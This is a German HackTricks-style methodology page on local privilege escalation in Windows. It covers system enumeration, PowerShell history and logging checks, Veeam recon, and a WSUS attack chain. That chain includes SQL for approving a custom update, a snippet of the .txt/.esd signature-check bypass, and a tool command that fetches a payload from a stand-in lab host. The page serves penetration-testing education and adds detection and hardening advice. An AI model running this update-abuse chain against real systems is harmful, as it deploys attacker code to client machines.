# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Lokale Rechteausweitung unter Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Bestes Tool zum Auffinden lokaler Windows-Rechteausweitungsvektoren:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Diese Seite fasst die allgemeine Methodik zur Rechteausweitung unter Windows aus mehreren grundlegenden Leitfäden zusammen.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Der praktische Ablauf der Aufklärung stützt sich außerdem auf Workshops und Checklisten aus der Community.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Das historische Angriffsmaterial umfasst die DerbyCon-Präsentation zur Rechteausweitung unter Windows.<sup>[[5]](#references)</sup>

Für einen kompakten Überblick verwenden Sie die [Checkliste zur lokalen Rechteausweitung](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Grundlagen zu Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Zugriffstoken

**Wenn Sie nicht wissen, was Windows-Zugriffstoken sind, lesen Sie vor dem Fortfahren die folgende Seite:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACLs – DACLs/SACLs/ACEs

**Weitere Informationen zu ACLs – DACLs/SACLs/ACEs – finden Sie auf der folgenden Seite:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Integritätsstufen

**Wenn Sie nicht wissen, was Integritätsstufen in Windows sind, lesen Sie vor dem Fortfahren die folgende Seite:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-Sicherheitskontrollen

Unter Windows gibt es verschiedene Mechanismen, die **die Aufklärung des Systems verhindern**, die Ausführung von Programmen unterbinden oder sogar **Ihre Aktivitäten erkennen** können. Sie sollten die folgende **Seite** **lesen** und vor Beginn der Aufklärung zur Rechteausweitung alle diese **Abwehrmechanismen** **aufspüren** und **auflisten** :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Physischer Zugriff kann außerdem dazu führen, dass eine Offline-Änderung des UEFI-NVRAM in eine DMA-Attacke vor dem Booten und eine Windows-Kette zum Patchen des `SYSTEM`-Speichers mündet:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Admin Protection / stille Erhöhung über UIAccess

Über `RAiLaunchAdminProcess` gestartete UIAccess-Prozesse können missbraucht werden, um ohne Rückfragen die Integritätsstufe „High“ zu erreichen, wenn die Secure-Path-Prüfungen von AppInfo umgangen werden. Den speziellen Workflow zum Umgehen von UIAccess/Admin Protection finden Sie hier:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Die Weitergabe der Barrierefreiheitseinstellungen über die Registrierung des sicheren Desktops kann für beliebige Schreibzugriffe auf die SYSTEM-Registrierung missbraucht werden (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Neuere Windows-Versionen bieten außerdem einen LPE-Angriffsweg über **SMB an beliebigen Ports** , bei dem eine lokale NTLM-Authentifizierung mit erhöhten Rechten über eine wiederverwendete SMB-TCP-Verbindung reflektiert wird:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Systeminformationen

Für die lokale Bestandsaufnahme in einer bestehenden PowerShell-Sitzung siehe [Windows-Aufklärung mit .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Diese Beispiele ergänzen die folgenden Prüfungen, ohne separate Aufklärungsprogramme zu starten.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Aufzählung von Versionsinformationen

Prüfen Sie, ob für die Windows-Version bekannte Schwachstellen existieren (prüfen Sie auch die installierten Patches).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Versions-Exploits

Diese [Website](https://msrc.microsoft.com/update-guide/vulnerability) ist hilfreich, um detaillierte Informationen zu Sicherheitslücken in Microsoft-Produkten zu finden. Diese Datenbank enthält mehr als 4.700 Sicherheitslücken und verdeutlicht die **enorme Angriffsfläche** einer Windows-Umgebung.

**Auf dem System**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas enthält watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — erfasst den Betriebssystembuild, installierte Updates und ausgewählte mögliche Sicherheitsbulletins; überprüfe das genaue Produkt und ersetzende Updates, bevor du ein Ergebnis als zutreffend einstufst.

Bei einem versionsspezifischen lokalen Exploit solltest du neben der Betriebssystemarchitektur auch die **Architektur des laufenden Prozesses** prüfen. Unter 64-Bit-Windows unterliegt ein 32-Bit-Prozess der [WOW64-Dateisystemumleitung](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` wird normalerweise auf das 32-Bit-Systemverzeichnis umgeleitet, während `%windir%\Sysnative` diesem Prozess Zugriff auf das native Systemverzeichnis ermöglicht. Für einen 64-Bit-Prozess ist der Alias nicht verfügbar. Ein Betriebssystembuild oder ein möglicher fehlender KB-Patch beweist nicht, dass ein Exploit funktioniert; vergleiche den laufenden Build, installierte oder ersetzende Updates, die Prozessarchitektur, und die Exploit-Voraussetzungen mit dem [Microsoft-Sicherheitsbulletin](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) zum konkreten Problem.

Ein Beispiel für speicherkorruption in einem Dienst findest du unter [clientgesteuerte Offsets im MIDI-Shared-Memory-Ringpuffer](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Die veröffentlichten Stack-Offsets gelten nur für den getesteten Build; der Zugriff als `LOCAL SERVICE` ist von dem späteren Schritt mit [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) zu `SYSTEM` zu unterscheiden.<sup>[[44]](#references)</sup>

**Lokal mit Systeminformationen**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**GitHub-Repositories mit Exploits:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Umgebung

Sind Anmeldedaten oder Juicy-Informationen in den Umgebungsvariablen gespeichert?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell-Verlauf

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Ein beschreibbares [PowerShell-Profil](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) ist ein separater Ansatzpunkt für die Ausführung beim Start. Prüfe, ob ein Benutzer mit höheren Berechtigungen dieses Profil tatsächlich lädt, bevor du es als Möglichkeit zur Rechteausweitung einstufst.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell-Transkriptdateien

Wie du dies aktivierst, erfährst du unter [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` ist nur ein Beispiel. Die [Transkriptionsrichtlinie von PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) speichert Dateien normalerweise im Ordner „Dokumente“ des jeweiligen Benutzers, aber eine Einstellung für `OutputDirectory` oder `Start-Transcript -OutputDirectory` kann die Dateien in einen gemeinsamen oder versteckten Ordner umleiten. Prüfe den tatsächlich verwendeten Ausgabepfad und die Datei-ACL, bevor du ein Transkript untersuchst: Es kann Befehlsargumente und Ausgaben enthalten, darunter auch Anmeldedaten. Ein lesbares Transkript ist nur dann ein Hinweis, wenn sein Inhalt eine nutzbare Identität mit höheren Berechtigungen offenlegt und diese Identität sich im relevanten Kontext anmelden kann.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell-Modulprotokollierung

Details zu PowerShell-Pipelineausführungen werden aufgezeichnet, darunter ausgeführte Befehle, Befehlsaufrufe und Teile von Skripten. Allerdings werden möglicherweise nicht alle Ausführungsdetails und Ausgabeergebnisse erfasst.

Befolgen Sie zum Aktivieren dieser Funktion die Anweisungen im Abschnitt „Transkriptionsdateien“ der Dokumentation und wählen Sie **„Modulprotokollierung“** statt **„PowerShell-Transkription“**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Die letzten 15 Ereignisse aus PowerShell-Protokollen können Sie mit folgendem Befehl anzeigen:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell-**Skriptblockprotokollierung**

Es wird eine vollständige Aufzeichnung der Aktivitäten und des gesamten Inhalts der Skriptausführung erfasst, sodass jeder Codeblock während seiner Ausführung dokumentiert wird. Dadurch bleibt ein umfassender Prüfpfad jeder Aktivität erhalten, der für die Forensik und die Analyse bösartigen Verhaltens wertvoll ist. Durch die Dokumentation sämtlicher Aktivitäten zum Zeitpunkt der Ausführung erhalten Sie detaillierte Einblicke in den Prozess.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Ereignisse der Skriptblockprotokollierung finden Sie in der Windows-Ereignisanzeige unter folgendem Pfad: **Anwendungs- und Dienstprotokolle > Microsoft > Windows > PowerShell > Betrieb**.\
Die letzten 20 Ereignisse können Sie mit folgendem Befehl anzeigen:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Interneteinstellungen

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Laufwerke

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Die vorherige Anleitung fasste das Risiko wie folgt zusammen:

Sie können das System kompromittieren, wenn die Updates nicht über http**S** , sondern über http angefordert werden.

Ein HTTP-WSUS-Endpunkt ist ein Prüfhinweis auf das Abfangen von Update-Metadaten. Die Ausnutzung hängt außerdem davon ab, ob der Client diesen WSUS-Server verwendet, ob ein Angreifer dessen Datenverkehr abfangen oder kontrollieren kann und welche Vertrauens- und Installationsrichtlinien für Updates auf dem Client gelten. Die URL allein ermöglicht keine Aussage über die Ausführung von Code. [Microsoft empfiehlt TLS für WSUS-Metadaten](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Prüfen Sie zunächst, ob das Netzwerk WSUS-Updates ohne SSL verwendet. Führen Sie dazu den folgenden Befehl in cmd aus:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Oder führen Sie den folgenden Befehl in PowerShell aus:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Wenn Sie eine Antwort wie eine der folgenden erhalten:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Und wenn `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` oder `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` gleich `1` ist.

In der ursprünglichen Aussage zur Anwendbarkeit hieß es:

Dann **ist es ausnutzbar.** Ist der letzte Registrierungseintrag gleich 0, wird der WSUS-Eintrag ignoriert.

Wenn `UseWUServer` auf `1` gesetzt ist, verwendet Windows Update den konfigurierten Intranetdienst. Dies bestätigt eine Voraussetzung für den HTTP-Abfangpfad, beweist jedoch nicht, dass ein Abfangen, die Annahme schädlicher Updates oder eine Installation mit erhöhten Rechten möglich ist. Bei `0` wird dieser bestimmte konfigurierte WSUS-Endpunkt von der Richtlinie nicht ausgewählt.

Um diese Schwachstellen auszunutzen, können Sie Tools wie [Wsuxploit](https://github.com/pimps/wsuxploit) und [pyWSUS ](https://github.com/GoSecure/pywsus) verwenden – dies sind als MiTM-Waffen konzipierte Exploit-Skripte, um gefälschte Updates in nicht per SSL geschützten WSUS-Datenverkehr einzuschleusen.

Lesen Sie hier die Untersuchung:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Den vollständigen Bericht hier lesen**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Im Grunde ist dies die Schwachstelle, die dieser Fehler ausnutzt:

> Wenn wir unseren lokalen Benutzerproxy ändern können und Windows Update den in den Internet-Explorer-Einstellungen konfigurierten Proxy verwendet, können wir [PyWSUS](https://github.com/GoSecure/pywsus) lokal ausführen, um unseren eigenen Datenverkehr abzufangen und auf unserem System Code mit erhöhten Rechten auszuführen.
>
> Da der WSUS-Dienst außerdem die Einstellungen des aktuellen Benutzers verwendet, greift er auch auf dessen Zertifikatspeicher zu. Wenn wir ein selbstsigniertes Zertifikat für den WSUS-Hostnamen generieren und dieses Zertifikat zum Zertifikatspeicher des aktuellen Benutzers hinzufügen, können wir sowohl HTTP- als auch HTTPS-WSUS-Datenverkehr abfangen. WSUS verwendet keine HSTS-ähnlichen Mechanismen, um eine TOFU-Validierung (Trust on First Use) des Zertifikats umzusetzen. Wenn das vorgelegte Zertifikat vom Benutzer als vertrauenswürdig eingestuft wird und den richtigen Hostnamen enthält, akzeptiert der Dienst es.

Sie können diese Schwachstelle mit dem Tool [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) ausnutzen (sobald es freigegeben wurde).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Von WSUS-Administratoren kontrollierte Updates

Ein separater Angriffsweg besteht, wenn die aktuelle Identität Updates auf einem WSUS-Server **veröffentlichen und genehmigen** kann. Prüfen Sie die effektive Mitgliedschaft in der Gruppe `WSUS Administrators` des Servers sowie alle delegierten WSUS-Berechtigungen. Ermitteln Sie anschließend die Clientcomputergruppe, die ein genehmigtes Update erhalten würde. [Microsoft verlangt WSUS-Administratorrechte, um Updates zu genehmigen](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), und [dokumentiert die Vertrauensbeziehung beim Veröffentlichen](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): Clients müssen dem Signaturzertifikat vertrauen, das für lokal veröffentlichte Inhalte verwendet wird. Vergewissern Sie sich, dass das betreffende Update signiert und akzeptiert ist, für das Ziel gilt und in einem Kontext mit höheren Berechtigungen installiert wird, bevor Sie dies als Möglichkeit zur Rechteausweitung einstufen. Ein HTTP-Wert für `WUServer` oder ein Gruppenname allein belegt nicht, dass diese Bedingungen erfüllt sind.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Missbrauch benutzerdefinierter Updates in SUSDB: nicht signierte Payloads über `.txt`/`.esd`

Hier liegt eine andere Verletzung der Vertrauensgrenze vor als beim Abfangen einer HTTP-WSUS-Verbindung: Voraussetzung ist ausreichender Zugriff auf die **gespeicherten Prozeduren der WSUS-Datenbank (`SUSDB`** , um ein benutzerdefiniertes Update zu veröffentlichen und zu genehmigen. Ein möglicher praktischer Zugangsweg ist das Weiterleiten eines WSUS-Computerkontos eines Upstream-Servers an einen separaten MSSQL-Server, auf dem `SUSDB` gehostet wird; die konkreten Voraussetzungen hängen von der Bereitstellung ab, ermitteln Sie daher zuerst die `EXECUTE`-Berechtigungen, statt SQL-Administratorrechte vorauszusetzen.<sup>[[38]](#references)[[39]](#references)</sup>

Für den separaten Angriffspfad, bei dem die WSUS-Clientauthentifizierung von HTTP/8530 an LDAP, SMB oder AD CS weitergeleitet wird, siehe [WSUS-HTTP für NTLM-Relay missbrauchen](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Externe Datenbankweiterleitung und Prozedurberechtigungen überprüfen

Bei Bereitstellungen, in denen WSUS einen externen SQL Server verwendet, prüfen Sie zunächst, ob sich das WSUS-Serverkonto bei der Datenbank authentifizieren kann und ob das NTLM-Relay diesen Listener erreicht. Die SQL-Rolle des Servers kann Prozeduren zum Veröffentlichen von Updates zugänglich machen, selbst wenn direkte Tabellenschreibvorgänge verweigert werden; ein fehlgeschlagenes `UPDATE` für `SUSDB` beweist nicht, dass die Veröffentlichung blockiert ist. Überprüfen Sie die effektive Identität, die Rollenmitgliedschaft und die Prozedurberechtigungen in einer autorisierten SQL-Sitzung, bevor Sie ein benutzerdefiniertes Update versuchen.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Die aktiven Prozedurdefinitionen und die installierte Datei `SoftwareDistributionPackage.xsd` sind hilfreich, um gültige Update-Metadaten zu rekonstruieren. Ein Bundle- übergeordnetes Element und ein Payload-Kind benötigen jeweils `UpdateIdentity` (Fragmenttyp `1`), `LocalizedProperties` (`4`) und `ExtendedProperties` (`2`); erfassen Sie die lokale Revisions-ID, die jeder Aufruf von `spImportUpdate` zurückgibt, und halten Sie die Bundle-Beziehung, Digests, Größe, Content-URL und Revision konsistent. Dies ist ein zustandsbehafteter Veröffentlichungsworkflow. Ein erfolgreicher Aufruf einer gespeicherten Prozedur allein ist daher kein Beweis für eine clientseitige Ausführung.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Update erstellen, Ziel festlegen und genehmigen

Der Workflow für benutzerdefinierte Updates verwendet legitime WSUS-Prozeduren als eingeschränkte Veröffentlichungs-API. Die wichtigen Zustandsübergänge sind:<sup>[[38]](#references)</sup>

| Phase | Relevante gespeicherte Prozeduren |
| --- | --- |
| Update-Metadaten importieren | `spImportUpdate` |
| XML-Fragmente für Voraussetzungen, lokalisierte und erweiterte Eigenschaften speichern | `spSaveXMLFragment` |
| Den Inhaltsdigest der vom Angreifer kontrollierten URL zuordnen | `spSetBatchURL` |
| Eine Computergruppe auflisten/erstellen und den Client hinzufügen | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Die Installation für diese Gruppe genehmigen | `spDeployUpdate` mit `@actionID = 0` und `@isAssigned = 1` |

Dateiname, Digests, Größe und Handler `CommandLineInstallation` müssen in den importierten Metadaten und Fragmenten übereinstimmen. Nachdem Sie die Inhalts-URL und die Zielgruppe zugewiesen haben, sieht die abschließende Genehmigung etwa wie folgt aus. Verwenden Sie neue Update-, Gruppen- und Bereitstellungskennungen, statt beispielhafte GUIDs wiederzuverwenden.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Umgehung der Signaturprüfung durch Erweiterungen

WSUS lehnt normalerweise beliebige unsignierte ausführbare Inhalte ab. In `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` setzt der .NET-Pfad `VerifyFile` das Flag für die Zertifikatsprüfung jedoch auf „false“, wenn der angegebene Dateiname auf `.txt` oder `.esd` endet; `CheckCertificateSignature` wird dann übersprungen, ohne zuvor nachzuweisen, dass es sich bei den Bytes um Text oder ein legitimes ESD-Image handelt. Daher kann eine unveränderte PE-Datei mit dem Namen `payload.exe.txt` beispielsweise die Inhaltsprüfung bestehen und später vom Befehlszeilen-Installationshandler des Updates gestartet werden. Dies ist ein Fehler durch Verwechslung von Richtlinie und Typ, keine Signaturfälschung.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS-kompatible Bereitstellung und Automatisierung

Der Aufruf von `spDeployUpdate` veranlasst WSUS, die registrierten Inhalte abzurufen. Der Ursprungsserver muss die HTTP-Anforderungen von BITS erfüllen: Eine erreichbare URL allein reicht nicht aus, da die Übertragung einen anfänglichen `HEAD`/`GET`-Ablauf und Bytebereichsanforderungen verwendet. Ein Server ohne Range-Unterstützung erzeugt ein WSUS-Synchronisierungsereignis `EventId=364` mit dem Hinweis, dass BITS den Range-Protokollheader benötigt.<sup>[[39]](#references)</sup>

Der Forschungs-PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) generiert das für die Import-/Fragment-/URL-/Gruppen-/Bereitstellungskette erforderliche SQL, enthält einen modifizierten MSSQL-Client zur Ausführung dieses SQL und liefert `BitsWebServer.py` für die Bereitstellung von Inhalten mit. Ein minimaler Aufruf in einer autorisierten Laborumgebung lautet:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Unbeaufsichtigte Ausführung und Persistenz durch Wiederholungsversuche

Die erforderliche Interaktion auf der Clientseite hängt von der Richtlinie ab. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates` Mit der Option `4 - Auto download and schedule install` wird ein genehmigtes Update nach dem festgelegten Zeitplan heruntergeladen und installiert, ohne dass der Benutzer es manuell auswählen muss. Bei Tests wurde eine Nutzlast, deren Update weiterhin fehlgeschlagen/unvollständig war, unmittelbar nach Beenden des Callback-Prozesses erneut angeboten. Wiederholungsversuche können somit zu einer wiederkehrenden Ausführung als Persistenzmechanismus werden; das fällt auf, weil der Client einen fehlgeschlagenen Updatezustand anzeigt.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Ansatzpunkte für Erkennung und Härtung

Nützliche Ansatzpunkte auf Server- und Clientseite entlang dieser Angriffskette sind:<sup>[[39]](#references)</sup>

- Überprüfen Sie die Ausführung von `SUSDB` auf `spCreateTargetGroup`, `spSetBatchURL` und `spDeployUpdate`; untersuchen Sie neu angelegte Zielgruppen, externe Ursprünge von Inhalten, Update-Nutzlasten mit den Endungen `.txt`/`.esd` sowie Bereitstellungen durch unerwartete Konten, insbesondere Nicht-Computerkonten.
- Prüfen Sie `C:\Program Files\Update Services\LogFiles` auf `ContentSyncAgent`, `FileVerified`, den falsch geschriebenen Eintrag `FileVerficationFailed` und `EventId=364`; gleichen Sie die Verifizierung mit der Dateiendung der Nutzlast und der Dateisignatur ab, statt der Endung zu vertrauen.
- Suchen Sie nach wiederholt fehlschlagenden bzw. erneut versuchten Windows-Update-Installationen sowie nach PE-Ausführungen oder unerwarteten Folgeprozessen bzw. Netzwerkaktivitäten von Inhalten mit den Namen `.txt` oder `.esd`.
- Erfordern Sie, sofern unterstützt, Extended Protection for Authentication für den Datenbankdienst und beschränken Sie den Netzwerkzugriff auf die Datenbank auf den WSUS-Server und autorisierte Administrationssysteme. Beschränken und überprüfen Sie die `EXECUTE`-Berechtigungen für die Prozeduren für benutzerdefinierte Updates.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Auto-Updater von Drittanbietern und Agent-IPC (lokale Rechteausweitung)

Viele Unternehmensagenten bieten eine IPC-Schnittstelle auf localhost und einen privilegierten Updatekanal. Kann die Registrierung auf einen Server des Angreifers umgeleitet werden und vertraut das Updateprogramm einer manipulierten Stammzertifizierungsstelle oder prüft es Signaturen nur unzureichend, kann ein lokaler Benutzer ein schädliches MSI bereitstellen, das der SYSTEM-Dienst installiert. Eine verallgemeinerte Technik (basierend auf der Netskope-stAgentSvc-Kette – CVE-2025-0309) finden Sie hier:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM über TCP 9401)

Die ursprüngliche versionsspezifische Beschreibung und der Hinweis zur Aufklärung lauteten:

Veeam B&R < `11.0.1.1261` stellt einen localhost-Dienst über **TCP/9401** bereit, der vom Angreifer kontrollierte Nachrichten verarbeitet und so beliebige Befehle als **NT AUTHORITY\SYSTEM** ermöglicht.<sup>[[12]](#references)</sup>

- **Aufklärung**: Prüfen Sie den Listener und die Version, z. B. mit `netstat -ano | findstr 9401` und `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication und Cloud Connect verwenden standardmäßig einen zentralen Sicherungsdienst über **TCP/9401**. [Der Sicherheitshinweis von Veeam](https://www.veeam.com/kb4424) beschreibt die nicht authentifizierte Offenlegung verschlüsselter Anmeldedaten der Konfigurationsdatenbank innerhalb des Perimeters des Sicherungsnetzwerks; Ein separates öffentliches PoC demonstriert einen Pfad zur Befehlsausführung als **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Der Dienst kann auch außerhalb von localhost gebunden sein; prüfen Sie daher die tatsächliche Adresse und PID.

- **Aufklärung**: Prüfen Sie, ob TCP/9401 zu `Veeam.Backup.Service.exe` gehört, und untersuchen Sie anschließend das installierte Produkt und die Patch-Metadaten. `netstat -ano | findstr 9401` und `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` sind Hinweise, aber keine vollständige Patch-Prüfung.
